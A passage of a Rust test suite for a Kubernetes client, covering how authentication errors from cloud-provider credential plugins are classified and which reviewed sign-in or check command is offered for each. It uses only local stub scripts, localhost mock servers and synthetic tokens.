    for (text, provider) in [
        (
            "Cannot list /api/v1/pods. AWS profile OCI: SSO session expired.",
            Provider::Aws,
        ),
        (
            "DigitalOcean context Azure: Not signed in.",
            Provider::DigitalOcean,
        ),
        ("AWS profile Rancher: Sign-in expired.", Provider::Aws),
    ] {
        assert_eq!(
            ProviderFailure::for_failure(&err(ErrorKind::Authentication, text)).map(|f| f.provider),
            Some(provider),
            "{text}"
        );
    }
    for text in [
        "xAWS: SSO session expired.",
        "AWS dev: SSO session expired.",
        "AWS profile a b: SSO session expired.",
        "Azure: SSO session lapsed.",
        "AWS profile dev: SSO session expired. Retry",
        "AWS profile : SSO session expired.",
        "The AWS SSO session expired.",
    ] {
        assert_eq!(
            ProviderFailure::for_failure(&err(ErrorKind::Authentication, text)),
            None,
            "{text}"
        );
    }
}

/// Error output of each provider's plugin or CLI, from the real `az` 2.90,
/// `gcloud` 591 (empty configs) and the plugins' sources.
const PROVIDER_OUTPUT: [(&str, &[&str], &str, FailureKind); 22] = [
    (
        "kubelogin",
        &["get-token", "--login", "azurecli", "--server-id", "s"],
        "failed to get token: AzureCLICredential: ERROR: Please run 'az login' to setup account.",
        FailureKind::NotSignedIn,
    ),
    (
        "kubelogin",
        &["get-token", "--server-id", "s"],
        "To sign in, use a web browser to open the page https://microsoft.com/devicelogin and enter the code ABCD1234 to authenticate.",
        FailureKind::SignInRequired,
    ),
    (
        "kubelogin",
        &["get-token", "--server-id", "s"],
        "AzureCLICredential: ERROR: AADSTS700082: The refresh token has expired due to inactivity.\nRun the command below to authenticate interactively; additional arguments may be added as needed:\naz login --tenant \"t\"",
        FailureKind::SignInExpired,
    ),
    (
        "kubelogin",
        &["get-token", "--server-id", "s"],
        "AzureCLICredential.GetToken(): Azure CLI requires multifactor authentication or additional claims. Run this command then retry the operation: az login --claims-challenge x",
        FailureKind::MfaRequired,
    ),
    (
        "kubelogin",
        &["get-token", "--server-id", "s"],
        "\"error_description\": \"AADSTS53003: Access has been blocked by Conditional Access policies.\"",
        FailureKind::MfaRequired,
    ),
    (
        "kubelogin",
        &["get-token", "--login", "spn"],
        "\"error_description\": \"AADSTS7000222: The provided client secret keys for app 'x' are expired.\"",
        FailureKind::CredentialsExpired,
    ),
    (
        "kubelogin",
        &["get-token", "--login", "spn"],
        "\"error_description\": \"AADSTS7000215: Invalid client secret provided.\"",
        FailureKind::CredentialsInvalid,
    ),
    (
        "kubelogin",
        &["get-token", "--login", "azurecli"],
        "failed to get token: AzureCLICredential: executable not found on path",
        FailureKind::CliMissing,
    ),
    (
        "kubelogin",
        &["get-token", "--server-id", "s"],
        "failed to get token: dial tcp: lookup login.microsoftonline.com: no such host",
        FailureKind::Unreachable,
    ),
    (
        "gke-gcloud-auth-plugin",
        &[],
        "failure while executing gcloud, with args [config config-helper --format=json]: exit status 1 (err: ERROR: (gcloud.config.config-helper) You do not currently have an active account selected.\nPlease run:\n\n  $ gcloud auth login\n\n)",
        FailureKind::NotSignedIn,
    ),
    (
        "gke-gcloud-auth-plugin",
        &[],
        "(err: ERROR: (gcloud.config.config-helper) There was a problem refreshing your current auth tokens: Reauthentication failed. cannot prompt during non-interactive execution.)",
        FailureKind::SignInExpired,
    ),
    (
        "gke-gcloud-auth-plugin",
        &["--use_application_default_credentials"],
        "cannot construct google default token source: google: could not find default credentials.",
        FailureKind::AppDefaultMissing,
    ),
    (
        "gke-gcloud-auth-plugin",
        &[],
        "failure while executing gcloud, with args [config config-helper --format=json]: exec: \"gcloud\": executable file not found in $PATH",
        FailureKind::CliMissing,
    ),
    (
        "oci",
        &["ce", "cluster", "generate-token", "--profile", "ops"],
        "ERROR: The session token has expired. Run oci session refresh or oci session authenticate.",
        FailureKind::SignInExpired,
    ),
    (
        "oci",
        &["ce", "cluster", "generate-token"],
        "ERROR: Could not find config file at /Users/u/.oci/config",
        FailureKind::NoCredentials,
    ),
    (
        "doctl",
        &[
            "kubernetes",
            "cluster",
            "kubeconfig",
            "exec-credential",
            "c",
        ],
        "Error: Unable to initialize DigitalOcean API client: access token is required. (hint: run 'doctl auth init')",
        FailureKind::NotSignedIn,
    ),
    (
        "doctl",
        &[
            "kubernetes",
            "cluster",
            "kubeconfig",
            "exec-credential",
            "c",
        ],
        "Error: GET https://api.digitalocean.com/v2/account: 401 Unable to authenticate you",
        FailureKind::CredentialsInvalid,
    ),
    (
        "tsh",
        &["kube", "credentials", "--proxy=t.example:443"],
        "ERROR: cannot relogin in non-interactive session",
        FailureKind::SignInExpired,
    ),
    (
        "tsh",
        &["kube", "credentials", "--proxy=t.example:443"],
        "having problems with relogin, please use 'tsh login/tsh kube login' manually",
        FailureKind::SignInExpired,
    ),
    (
        "kubelogin",
        &[
            "get-token",
            "--oidc-issuer-url=https://idp",
            "--oidc-client-id=k",
        ],
        "could not open the browser: exec: \"open\": not found\n\nPlease visit the following URL in your browser manually: http://localhost:8000",
        FailureKind::SignInRequired,
    ),
    (
        "rancher",
        &["token", "--server", "r"],
        "error logging user in: no username given on input",
        FailureKind::SignInRequired,
    ),
    (
        "kubelogin",
        &["get-token", "--server-id", "s"],
        "x509: certificate signed by unknown authority",
        FailureKind::Tls,
    ),
];

#[test]
fn each_providers_failures_are_classified_from_its_plugin_and_cli_output() {
    for (name, arguments, output, kind) in PROVIDER_OUTPUT {
        let executable = PathBuf::from("/opt/homebrew/bin").join(name);
        let arguments: Vec<String> = arguments.iter().map(|a| (*a).to_owned()).collect();
        let failure = ProviderFailure::diagnose(&executable, &arguments, output);
        assert_eq!(failure.map(|f| f.kind), Some(kind), "{name} {output}");
    }
    // An unknown plugin is never classified.
    assert_eq!(
        ProviderFailure::diagnose(Path::new("/bin/helper"), &[], "Please run 'az login'"),
        None
    );
}

#[test]
fn plugins_are_recognised_by_executable_and_arguments() {
    let of = |name: &str, args: &[&str]| {
        Provider::of(
            &Path::new("/usr/local/bin").join(name),
            &args.iter().map(|a| (*a).to_owned()).collect::<Vec<_>>(),
        )
    };
    assert_eq!(of("aws", &["eks", "get-token"]), Some(Provider::Aws));
    assert_eq!(of("aws", &["sts", "get-caller-identity"]), None);
    assert_eq!(
        of("kubelogin", &["get-token", "--server-id", "s"]),
        Some(Provider::Azure)
    );
    // int128/kubelogin shares the name: its issuer flag tells them apart.
    assert_eq!(
        of("kubelogin", &["get-token", "--oidc-issuer-url=https://idp"]),
        Some(Provider::Oidc)
    );
    assert_eq!(
        of("kubectl", &["oidc-login", "get-token"]),
        Some(Provider::Oidc)
    );
    assert_eq!(of("gke-gcloud-auth-plugin", &[]), Some(Provider::Google));
    assert_eq!(
        of("oci", &["ce", "cluster", "generate-token"]),
        Some(Provider::Oracle)
    );
    assert_eq!(
        of(
            "doctl",
            &["kubernetes", "cluster", "kubeconfig", "exec-credential"]
        ),
        Some(Provider::DigitalOcean)
    );
    assert_eq!(
        of("tsh", &["kube", "credentials"]),
        Some(Provider::Teleport)
    );
    assert_eq!(of("pinniped", &["login", "oidc"]), Some(Provider::Oidc));
    assert_eq!(of("rancher", &["token"]), Some(Provider::Rancher));
    assert_eq!(of("synthetic-helper", &["get-token"]), None);
}

/// A provider plugin and, beside it, the CLI its sign-in runs.
#[cfg(unix)]
async fn provider_request(
    fixture: &Fixture,
    plugin: &str,
    cli: Option<&str>,
    args: &[&str],
    env: serde_json::Value,
) -> ExecTrustRequest {
    std::fs::create_dir_all(fixture.0.join("bin")).unwrap();
    for name in std::iter::once(plugin).chain(cli) {
        let path = fixture.file(&format!("bin/{name}"), "#!/bin/sh\nexit 0\n");
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o700)).unwrap();
    }
    let config = fixture.config(json!({
        "apiVersion": "client.authentication.k8s.io/v1beta1",
        "command": fixture.0.join("bin").join(plugin),
        "args": args,
        "env": env,
    }));
    inspect_auth(std::slice::from_ref(&config), "chosen")
        .await
        .unwrap()
        .unwrap()
}

#[cfg(unix)]
#[tokio::test]
async fn each_provider_offers_its_own_sign_in_command() {
    let fixture = Fixture::new();
    let bin = fixture.0.join("bin");
    let command = |request: &ExecTrustRequest, provider, kind| {
        ProviderFailure::new(provider, kind)
            .command(request)
            .unwrap()
    };
    // Azure: `az login` for the azurecli mode, with the plugin's tenant.
    let azure = provider_request(
        &fixture,
        "kubelogin",
        Some("az"),
        &[
            "get-token",
            "--login",
            "azurecli",
            "--server-id",
            "s",
            "--tenant-id",
            "t1",
        ],
        json!([]),
    )
    .await;
    let az = command(&azure, Provider::Azure, FailureKind::NotSignedIn).unwrap();
    assert_eq!(az.executable, bin.join("az"));
    assert_eq!(az.arguments, ["login", "--tenant", "t1"]);
    assert_eq!(az.provider, Provider::Azure);
    for kind in [FailureKind::SignInExpired, FailureKind::MfaRequired] {
        assert!(command(&azure, Provider::Azure, kind).is_some());
    }
    assert!(command(&azure, Provider::Azure, FailureKind::CredentialsExpired).is_none());
    // Device code (the default) and AAD_LOGIN_METHOD=devicecode sign in by
    // themselves on an interactive run: no command.
    let device = provider_request(
        &fixture,
        "kubelogin",
        Some("az"),
        &["get-token", "--server-id", "s"],
        json!([]),
    )
    .await;
    assert!(command(&device, Provider::Azure, FailureKind::NotSignedIn).is_none());
    let by_env = provider_request(
        &fixture,
        "kubelogin",
        Some("az"),
        &["get-token", "--server-id", "s"],
        json!([{"name":"AAD_LOGIN_METHOD","value":"azurecli"}]),
    )
    .await;
    assert!(command(&by_env, Provider::Azure, FailureKind::NotSignedIn).is_some());
    // Google: gcloud beside the plugin.
    let google = provider_request(
        &fixture,
        "gke-gcloud-auth-plugin",
        Some("gcloud"),
        &[],
        json!([]),
    )
    .await;
    let gcloud = command(&google, Provider::Google, FailureKind::SignInExpired).unwrap();
    assert_eq!(gcloud.executable, bin.join("gcloud"));
    assert_eq!(gcloud.arguments, ["auth", "login"]);
    assert_eq!(
        command(&google, Provider::Google, FailureKind::AppDefaultMissing)
            .unwrap()
            .arguments,
        ["auth", "application-default", "login"]
    );
    // On application default credentials, any expiry renews those.
    let adc = provider_request(
        &fixture,
        "gke-gcloud-auth-plugin",
        Some("gcloud"),
        &["--use_application_default_credentials"],
        json!([]),
    )
    .await;
    assert_eq!(
        command(&adc, Provider::Google, FailureKind::SignInExpired)
            .unwrap()
            .arguments,
        ["auth", "application-default", "login"]
    );
    // Oracle's profile and region may come from the environment; its
    // command may ask on the sheet.
    let by_env = provider_request(
        &fixture,
        "oci",
        None,
        &["ce", "cluster", "generate-token", "--cluster-id", "c", "--auth", "security_token"],
        json!([{"name":"OCI_CLI_PROFILE","value":"ops"},{"name":"OCI_CLI_REGION","value":"eu-frankfurt-1"}]),
    )
    .await;
    let oci = command(&by_env, Provider::Oracle, FailureKind::SignInExpired).unwrap();
    assert_eq!(
        oci.arguments,
        [
            "session",
            "authenticate",
            "--profile-name",
            "ops",
            "--region",
            "eu-frankfurt-1"
        ]
    );
    assert!(oci.reads_input);
    // Oracle: a browser session for the plugin's profile and region.
    let oracle = provider_request(
        &fixture,
        "oci",
        None,
        &[
            "ce",
            "cluster",
            "generate-token",
            "--cluster-id",
            "c",
            "--region",
            "ap-singapore-1",
            "--profile",
            "ops",
            "--auth",
            "security_token",
        ],
        json!([]),
    )
    .await;
    let oci = command(&oracle, Provider::Oracle, FailureKind::SignInExpired).unwrap();
    assert_eq!(
        oci.arguments,
        [
            "session",
            "authenticate",
            "--profile-name",
            "ops",
            "--region",
            "ap-singapore-1"
        ]
    );
    assert_eq!(oci.subject.as_deref(), Some("profile ops"));
    // Teleport: the plugin's proxy.
    let teleport = provider_request(
        &fixture,
        "tsh",
        None,
        &[
            "kube",
            "credentials",
            "--kube-cluster=k",
            "--proxy=t.example:443",
        ],
        json!([]),
    )
    .await;
    assert_eq!(
        command(&teleport, Provider::Teleport, FailureKind::SignInExpired)
            .unwrap()
            .arguments,
        ["login", "--proxy=t.example:443"]
    );
    // DigitalOcean's `doctl auth init` reads a token from a terminal.
    let ocean = provider_request(
        &fixture,
        "doctl",
        None,
        &[
            "kubernetes",
            "cluster",
            "kubeconfig",
            "exec-credential",
            "--context",
            "ops",
            "c",
        ],
        json!([]),
    )
    .await;
    let failure = ProviderFailure::new(Provider::DigitalOcean, FailureKind::NotSignedIn);
    assert!(failure.command(&ocean).unwrap().is_none());
    assert!(failure.fixed_in_terminal(false));
    // Another provider's failure is not this plugin's.
    assert!(
        ProviderFailure::new(Provider::Aws, FailureKind::SsoExpired)
            .command(&ocean)
            .is_err()
    );
}

#[cfg(unix)]
#[tokio::test]
async fn a_plugin_stopped_while_it_waits_for_a_sign_in_asks_for_one() {
    let fixture = Fixture::new();
    let device = provider_request(
        &fixture,
        "kubelogin",
        None,
        &["get-token", "--server-id", "s"],
        json!([]),
    )
    .await;
    let waiting = timed_out(
        &device,
        "To sign in, use a web browser to open the page https://microsoft.com/devicelogin and enter the code ABCD to authenticate.",
    );
    assert_eq!(waiting.kind, ErrorKind::Authentication);
    assert_eq!(waiting.message, "Azure: Sign-in required.");
    // An unknown plugin that printed a sign-in page.
    let other = provider_request(&fixture, "sso-helper", None, &[], json!([])).await;
    let generic = timed_out(&other, "Open https://sso.example/device to continue");
    assert_eq!(generic.kind, ErrorKind::Authentication);
    // A plugin that printed nothing useful timed out.
    assert_eq!(timed_out(&other, "").kind, ErrorKind::Timeout);
    // A URL in output that names another failure is not a sign-in page.
    let google = provider_request(&fixture, "gke-gcloud-auth-plugin", None, &[], json!([])).await;
    assert_eq!(
        timed_out(
            &google,
            "Retrying https://oauth2.googleapis.com/token: dial tcp: i/o timeout"
        )
        .kind,
        ErrorKind::Timeout
    );
    // `aws eks get-token` never waits for a person.
    let aws = provider_request(&fixture, "aws", None, &["eks", "get-token"], json!([])).await;
    assert_eq!(
        timed_out(
            &aws,
            "Could not connect to the endpoint URL: https://sts.amazonaws.com"
        )
        .kind,
        ErrorKind::Timeout
    );
}

#[test]
fn aws_profile_comes_from_the_helper_argument_then_its_environment() {
    let args = |a: &[&str]| a.iter().map(|s| s.to_string()).collect::<Vec<_>>();
    let env = |v: &str| vec![("AWS_PROFILE".to_owned(), v.to_owned())];
    assert_eq!(
        aws_profile(
            &args(&["eks", "get-token", "--profile", "dev"]),
            &env("other")
        ),
        Some("dev".into())
    );
    assert_eq!(
        aws_profile(&args(&["eks", "get-token", "--profile=dev"]), &[]),
        Some("dev".into())
    );
    assert_eq!(
        aws_profile(&args(&["eks", "get-token"]), &env("ops")),
        Some("ops".into())
    );
    assert_eq!(aws_profile(&args(&["eks", "get-token"]), &[]), None);
    // Never another flag or a value that splits into arguments.
    assert_eq!(aws_profile(&args(&["--profile", "--debug"]), &[]), None);
    assert_eq!(aws_profile(&args(&[]), &env("a b")), None);
}

#[cfg(unix)]
#[tokio::test]
async fn an_expired_aws_sso_session_is_classified_and_its_sign_in_runs_as_reviewed() {
    let fixture = Fixture::new();
    let log = fixture.0.join("aws-calls");
    let helper = aws_helper(
        &fixture,
        &format!(
            "echo \"$*\" >> '{log}'\ncase \"$1\" in\n  --region) echo '{SSO_EXPIRED}' >&2; exit 255;;\n  sso) echo 'Then enter the code:'; echo 'ABCD-EFGH' >&2; [ \"$AWS_CONFIG_FILE\" = '/owned/config' ] || exit 7; [ \"$PYTHONUNBUFFERED\" = 1 ] || exit 8; exit 0;;\nesac\nexit 9",
            log = log.display()
        ),
    );
    let config = fixture.config(aws_exec(
        &helper,
        &[
            "--region",
            "eu-west-1",
            "eks",
            "get-token",
            "--cluster-name",
            "c",
            "--profile",
            "dev",
        ],
        json!([{"name":"AWS_CONFIG_FILE","value":"/owned/config"}]),
    ));
    let request = inspect_auth(std::slice::from_ref(&config), "chosen")
        .await
        .unwrap()
        .unwrap();
    let selected = selected(std::slice::from_ref(&config), "chosen").unwrap();
    let exec = exec_config(&selected.kubeconfig, "chosen")
        .unwrap()
        .unwrap();
    let failure = execute(&exec, &request, None).await.unwrap_err();
    assert_eq!(failure.kind, ErrorKind::Authentication);
    assert_eq!(failure.message, "AWS profile dev: SSO session expired.");
    assert_eq!(
        ProviderFailure::for_failure(&failure),
        Some(aws(FailureKind::SsoExpired))
    );
    assert!(
        !failure.message.contains("refresh failed"),
        "helper output stays withheld"
    );

    let command = aws(FailureKind::SsoExpired)
        .command(&request)
        .unwrap()
        .unwrap();
    assert_eq!(command.action, ProviderAction::SignIn);
    assert_eq!(command.subject.as_deref(), Some("profile dev"));
    assert_eq!(command.executable, request.executable);
    assert_eq!(command.arguments, ["sso", "login", "--profile", "dev"]);
    assert_eq!(command.environment_names(), ["AWS_CONFIG_FILE"]);
    assert_eq!(
        command.command_line(),
        format!("{} sso login --profile dev", helper.display())
    );
    assert!(!format!("{command:?}").contains("/owned/config"));
    let (sender, mut receiver) = mpsc::channel(16);
    command.run(sender, None).await.unwrap();
    let mut output = Vec::new();
    while let Ok(chunk) = receiver.try_recv() {
        output.extend(chunk);
    }
    let output = String::from_utf8(output).unwrap();
    assert!(output.contains("Then enter the code:") && output.contains("ABCD-EFGH"));
    let calls = std::fs::read_to_string(&log).unwrap();
    assert_eq!(calls.lines().filter(|l| l.starts_with("sso")).count(), 1);
    assert!(calls.contains("sso login --profile dev"));

    // A changed executable is a new command: it never runs.
    assert!(command.executable_unchanged());
    std::fs::write(&helper, "#!/bin/sh\nexit 0\n").unwrap();
    assert!(!command.executable_unchanged());
    let (sender, _receiver) = mpsc::channel(16);
    assert_eq!(
        command.run(sender, None).await.unwrap_err().kind,
        ErrorKind::UnsupportedAuth
    );
}

#[cfg(unix)]
#[tokio::test]
async fn a_failed_provider_sign_in_reports_its_exit_status() {
    let fixture = Fixture::new();
    let helper = aws_helper(&fixture, "echo 'denied' >&2\nexit 3");
    let config = fixture.config(aws_exec(&helper, &["eks", "get-token"], json!([])));
    let request = inspect_auth(std::slice::from_ref(&config), "chosen")
        .await
        .unwrap()
        .unwrap();
    let command = aws(FailureKind::SsoExpired)
        .command(&request)
        .unwrap()
        .unwrap();
    assert_eq!(
        command.arguments,
        ["sso", "login"],
        "no profile: none is passed"
    );
    let (sender, _receiver) = mpsc::channel(16);
    let failure = command.run(sender, None).await.unwrap_err();
    assert_eq!(failure.message, "aws exited with status 3.");
    // A failure the CLI explains is classified like the helper's.
    std::fs::write(
        &helper,
        "#!/bin/sh\necho 'aws: [ERROR]: Could not connect to the endpoint URL: \"https://oidc.example/\"' >&2\nexit 255\n",
    )
    .unwrap();
    let command = aws(FailureKind::SsoExpired)
        .command(&request)
        .unwrap()
        .unwrap();
    let (sender, _receiver) = mpsc::channel(16);
    let failure = command.run(sender, None).await.unwrap_err();
    assert_eq!(failure.message, "AWS: Cannot reach AWS.");
    // Not an aws eks helper: no provider command.
    let other = fixture.helper("exit 0");
    let config = fixture.config(aws_exec(&other, &["eks", "get-token"], json!([])));
    let request = inspect_auth(std::slice::from_ref(&config), "chosen")
        .await
        .unwrap()
        .unwrap();
    assert!(aws(FailureKind::SsoExpired).command(&request).is_err());
}

#[cfg(unix)]
#[tokio::test]
async fn each_aws_failure_gets_its_own_recovery_command_or_none() {
    let fixture = Fixture::new();
    let helper = aws_helper(&fixture, "exit 0");
    let config = fixture.config(aws_exec(
        &helper,
        &[
            "--region",
            "eu-west-1",
            "eks",
            "get-token",
            "--cluster-name",
            "c",
        ],
        json!([{"name":"AWS_PROFILE","value":"dev"}]),
    ));
    let request = inspect_auth(std::slice::from_ref(&config), "chosen")
        .await
        .unwrap()
        .unwrap();
    let command = |failure: ProviderFailure| failure.command(&request).unwrap();
    let sso = command(aws(FailureKind::SsoExpired)).unwrap();
    assert_eq!(sso.arguments, ["sso", "login", "--profile", "dev"]);
    let login = command(aws(FailureKind::LoginExpired)).unwrap();
    assert_eq!(login.action, ProviderAction::SignIn);
    assert_eq!(
        login.arguments,
        ["login", "--profile", "dev", "--region", "eu-west-1"]
    );
    let check = command(aws(FailureKind::Rejected)).unwrap();
    assert_eq!(check.action, ProviderAction::Check);
    assert_eq!(
        check.arguments,
        [
            "sts",
            "get-caller-identity",
            "--output",
            "json",
            "--profile",
            "dev",
            "--region",
            "eu-west-1"
        ]
    );
    assert_eq!(check.environment_names(), ["AWS_PROFILE"]);
    // Each command is approved on its own.
    assert_ne!(sso.binding(), login.binding());
    assert_ne!(login.binding(), check.binding());
    for failure in [
        aws(FailureKind::MfaRequired),
        aws(FailureKind::NoCredentials),
        aws(FailureKind::ProfileMissing),
        aws(FailureKind::ProcessFailed),
        aws(FailureKind::CredentialsExpired),
        aws(FailureKind::CredentialsInvalid),
        aws(FailureKind::Tls),
        aws(FailureKind::Unreachable),
    ] {
        assert!(command(failure).is_none(), "{failure:?}");
    }
}

#[cfg(unix)]
#[tokio::test]
async fn eks_rejecting_an_aws_token_names_the_profile_and_is_not_replayed() {
    use tokio::net::TcpListener;
    let fixture = Fixture::new();
    let count = fixture.0.join("count");
    let output = credential(
        "client.authentication.k8s.io/v1beta1",
        json!({"token":"k8s-aws-v1.synthetic"}),
    );
    let helper = aws_helper(
        &fixture,
        &format!("printf x >> '{}'\nprintf '%s' '{output}'", count.display()),
    );
    let config = fixture.config(aws_exec(
        &helper,
        &["eks", "get-token", "--cluster-name", "c"],
        json!([{"name":"AWS_PROFILE","value":"cag_uat"}]),
    ));
    let mut provider = provider_for(config).await;
    assert_eq!(
        AuthSession(provider.clone()).terminal_environment(),
        [("AWS_PROFILE".to_owned(), "cag_uat".to_owned())]
    );
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    Arc::get_mut(&mut provider).unwrap().config.cluster_url =
        format!("http://{addr}").parse().unwrap();
    let (done, mut finished) = tokio::sync::oneshot::channel::<()>();
    let server = tokio::spawn(async move {
        let mut requests = 0;
        loop {
            let mut stream = tokio::select! {
                accepted = listener.accept() => accepted.unwrap().0,
                _ = &mut finished => break,
            };
            requests += 1;
            let mut request = Vec::new();
            loop {
                let mut buffer = [0; 1024];
                let n = stream.read(&mut buffer).await.unwrap();
                request.extend_from_slice(&buffer[..n]);
                if n == 0 || request.windows(4).any(|part| part == b"\r\n\r\n") {
                    break;
                }
            }
            stream
                .write_all(b"HTTP/1.1 401 Unauthorized\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}")
                .await
                .unwrap();
        }
        requests
    });
    let client = provider.client(false);
    let request = || {
        http::Request::builder()
            .method("PATCH")
            .uri("/synthetic-resource")
            .body(kube::client::Body::empty())
            .unwrap()
    };
    let rejected = client.send(request()).await.unwrap_err();
    assert!(
        rejected
            .to_string()
            .contains("AWS profile cag_uat: EKS rejected the token."),
        "{rejected}"
    );
    // Within the cooldown the same failure answers without a new request.
    let again = client.send(request()).await.unwrap_err();
    assert!(
        again
            .to_string()
            .contains("AWS profile cag_uat: EKS rejected the token.")
    );
    assert_eq!(
        ProviderFailure::for_failure(&provider.state.lock().await.error.clone().unwrap()),
        Some(aws(FailureKind::Rejected))
    );
    done.send(()).unwrap();
    assert_eq!(
        server.await.unwrap(),
        1,
        "the rejected request is never replayed"
    );
    assert_eq!(std::fs::read(&count).unwrap(), b"x");
}

#[cfg(unix)]
#[tokio::test]
async fn approval_bindings_follow_every_reviewed_part_and_keep_no_values() {
    let fixture = Fixture::new();
    let helper = aws_helper(&fixture, "exit 0");
    let bind = |args: &[&str], value: &str| {
        let config = fixture.config(aws_exec(
            &helper,
            args,
            json!([{"name":"AWS_SECRET_HINT","value":value}]),
        ));
        async move {
            inspect_auth(std::slice::from_ref(&config), "chosen")
                .await
                .unwrap()
                .unwrap()
        }
    };
    let base = bind(&["eks", "get-token"], "never-stored").await;
    let binding = base.binding();
    assert_eq!(
        binding,
        bind(&["eks", "get-token"], "never-stored").await.binding()
    );
    assert!(!format!("{binding:?}").contains("never-stored"));
    assert_eq!(binding.environment_names, ["AWS_SECRET_HINT"]);
    assert_eq!(binding.protocol, "client.authentication.k8s.io/v1beta1");
    assert!(binding.source.contains("chosen"));
    assert_eq!(binding.fingerprint, base.review_fingerprint());
    let value = bind(&["eks", "get-token"], "changed").await.binding();
    assert_ne!(value.environment_sha256, binding.environment_sha256);
    assert_ne!(value.fingerprint, binding.fingerprint);
    let args = bind(&["eks", "get-token", "--profile", "x"], "never-stored")
        .await
        .binding();
    assert_ne!(args.arguments_sha256, binding.arguments_sha256);
    assert!(base.executable_unchanged());
    std::fs::write(&helper, "#!/bin/sh\nexit 1\n").unwrap();
    assert!(!base.executable_unchanged());
    assert_ne!(
        bind(&["eks", "get-token"], "never-stored")
            .await
            .binding()
            .executable_sha256,
        binding.executable_sha256
    );
}

#[tokio::test]
async fn an_expired_client_certificate_is_left_to_the_server() {
    use base64::Engine as _;
    let fixture = Fixture::new();
    let config = |year: i32| {
        let mut params = rcgen::CertificateParams::new(vec!["owned".to_owned()]).unwrap();
        params.not_before = rcgen::date_time_ymd(2020, 1, 1);
        params.not_after = rcgen::date_time_ymd(year, 1, 2);
        let key = rcgen::KeyPair::generate().unwrap();
        let certificate = params.self_signed(&key).unwrap();
        let b64 = |text: String| base64::engine::general_purpose::STANDARD.encode(text);
        fixture.file(
            &format!("cert-{year}"),
            &json!({"apiVersion":"v1","kind":"Config",
                "clusters":[{"name":"test","cluster":{"server":"https://localhost:65534"}}],
                "users":[{"name":"test","user":{
                    "client-certificate-data": b64(certificate.pem()),
                    "client-key-data": b64(key.serialize_pem())}}],
                "contexts":[{"name":"chosen","context":{"cluster":"test","user":"test"}}]})
            .to_string(),
        )
    };
    // This Mac's clock may be ahead: the server's 401 decides (see below).
    assert!(
        Connection::load_selected(&[config(2021)], "chosen", 1, None)
            .await
            .is_ok()
    );
    assert!(
        Connection::load_selected(&[config(2099)], "chosen", 1, None)
            .await
            .is_ok()
    );
    // With a token as well, the expired certificate is not the credential.
    let both = config(2021);
    let mut value: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&both).unwrap()).unwrap();
    value["users"][0]["user"]["token"] = json!("synthetic-token");
    std::fs::write(&both, value.to_string()).unwrap();
    assert!(
        Connection::load_selected(&[both], "chosen", 1, None)
            .await
            .is_ok()
    );
}

#[tokio::test]
async fn a_401_after_the_client_certificate_expired_names_the_expiry() {
    use tokio::net::TcpListener;
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        while let Ok((mut stream, _)) = listener.accept().await {
            let mut request = Vec::new();
            loop {
                let mut buffer = [0; 1024];
                let n = stream.read(&mut buffer).await.unwrap_or(0);
                request.extend_from_slice(&buffer[..n]);
                if n == 0 || request.windows(4).any(|part| part == b"\r\n\r\n") {
                    break;
                }
            }
            let _ = stream
                .write_all(b"HTTP/1.1 401 Unauthorized\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}")
                .await;
        }
    });
    let inner = configured_client(
        Config::new(format!("http://{addr}").parse().unwrap()),
        false,
        None,
    )
    .unwrap();
    let request = || {
        http::Request::builder()
            .uri("/api/v1/pods")
            .body(kube::client::Body::empty())
            .unwrap()
    };
    let expired = DateTime::parse_from_rfc3339("2026-11-19T08:42:00Z")
        .unwrap()
        .to_utc();
    let failure = certificate_client(inner.clone(), expired, "default".into())
        .send(request())
        .await
        .unwrap_err();
    assert!(
        failure
            .to_string()
            .contains("Client certificate expired on 2026-11-19 08:42 UTC."),
        "{failure}"
    );
    // Before its expiry a 401 is the server's own answer.
    let later = Utc::now() + chrono::Duration::days(30);
    let response = certificate_client(inner, later, "default".into())
        .send(request())
        .await
        .unwrap();
    assert_eq!(response.status(), 401);
}

/// ack-ram-tool and tke-cam-tool failures: the real `aliyun` 3.5.1 and
/// `tccli` 3.1.171 output (empty or fake credentials), and the aliyun CLI
/// library's own messages, which ack-ram-tool passes through.
const CLOUD_OUTPUT: [(&str, &str, FailureKind); 13] = [
    (
        "ack-ram-tool",
        "error: get credentials: CloudSSO access token is expired, please re-login with command: aliyun configure --profile ops",
        FailureKind::SsoExpired,
    ),
    (
        "ack-ram-tool",
        "error: get credentials: SSO session \"corp\" is not logged in or has expired; run `aliyun configure sso login --sso-session corp`",
        FailureKind::SignInExpired,
    ),
    (
        "ack-ram-tool",
        "error: get credentials: refresh token is empty, please re-authenticate, cmd: aliyun configure --mode OAuth --profile ops",
        FailureKind::LoginExpired,
    ),
    (
        "ack-ram-tool",
        "error: get credentials: not found any configs for credentials, please configure credentials",
        FailureKind::NoCredentials,
    ),
    (
        "ack-ram-tool",
        "ERROR: profile default is not configure yet, run `aliyun configure --profile default` first",
        FailureKind::ProfileMissing,
    ),
    (
        "ack-ram-tool",
        "ERROR: unknown profile nope, run configure to check",
        FailureKind::ProfileMissing,
    ),
    (
        "ack-ram-tool",
        "{\"message\":\"Specified access key is not found.\",\"error_code\":\"InvalidAccessKeyId.NotFound\",\"status_code\":404}",
        FailureKind::CredentialsInvalid,
    ),
    (
        "ack-ram-tool",
        "{\"message\":\"Specified SecurityToken is malformed\",\"error_code\":\"InvalidSecurityToken.Malformed\",\"status_code\":400}",
        FailureKind::CredentialsInvalid,
    ),
    (
        "ack-ram-tool",
        "SDKError:\n StatusCode: 400\n Code: InvalidSecurityToken.Expired\n Message: Specified SecurityToken is expired.",
        FailureKind::CredentialsExpired,
    ),
    (
        "tke-cam-tool",
        "[TencentCloudSDKException] code:AuthFailure.SecretIdNotFound message:SecretId不存在，请输入正确的密钥。 requestId:16a37e66",
        FailureKind::CredentialsInvalid,
    ),
    (
        "tke-cam-tool",
        "secretId is invalid",
        FailureKind::NoCredentials,
    ),
    (
        "tke-cam-tool",
        "[TencentCloudSDKException] code:AuthFailure.TokenFailure message:token failure",
        FailureKind::SignInExpired,
    ),
    (
        "tke-cam-tool",
        "dial tcp: lookup tke.tencentcloudapi.com: no such host",
        FailureKind::Unreachable,
    ),
];

#[test]
fn alibaba_and_tencent_plugin_failures_are_classified() {
